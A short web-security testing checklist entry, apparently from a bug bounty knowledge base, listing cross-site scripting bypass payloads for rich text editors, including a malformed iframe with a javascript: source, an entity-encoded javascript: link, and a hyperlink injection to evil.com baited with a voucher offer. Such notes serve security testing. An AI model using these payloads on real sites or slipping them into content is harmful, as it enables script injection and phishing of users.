---
source: sec-88
source_url: https://github.com/h0tak88r/Sec-88
source_path: web-appsec/features-abuse/rich-editor-text.md
license: unknown (see source repo)
ingested_at: 2026-11-10
vuln_class: web-appsec
node_type: kb
---

# Rich Editor/Text

*   [ ] **XSS Bypass for Rich Text Editors**

    ```js
    First, try all the built-in functions like bold, links, and embedded images.

    <</p>iframe src=javascript:alert()//
    <a href="aaa:bbb">x</a>
    <a href="j%26Tab%3bavascript%26colon%3ba%26Tab%3blert()">x</a>

    [Click on me to claim 100$ vouchers](<https://evil.com>) -> Hyperlink Injection
    ```
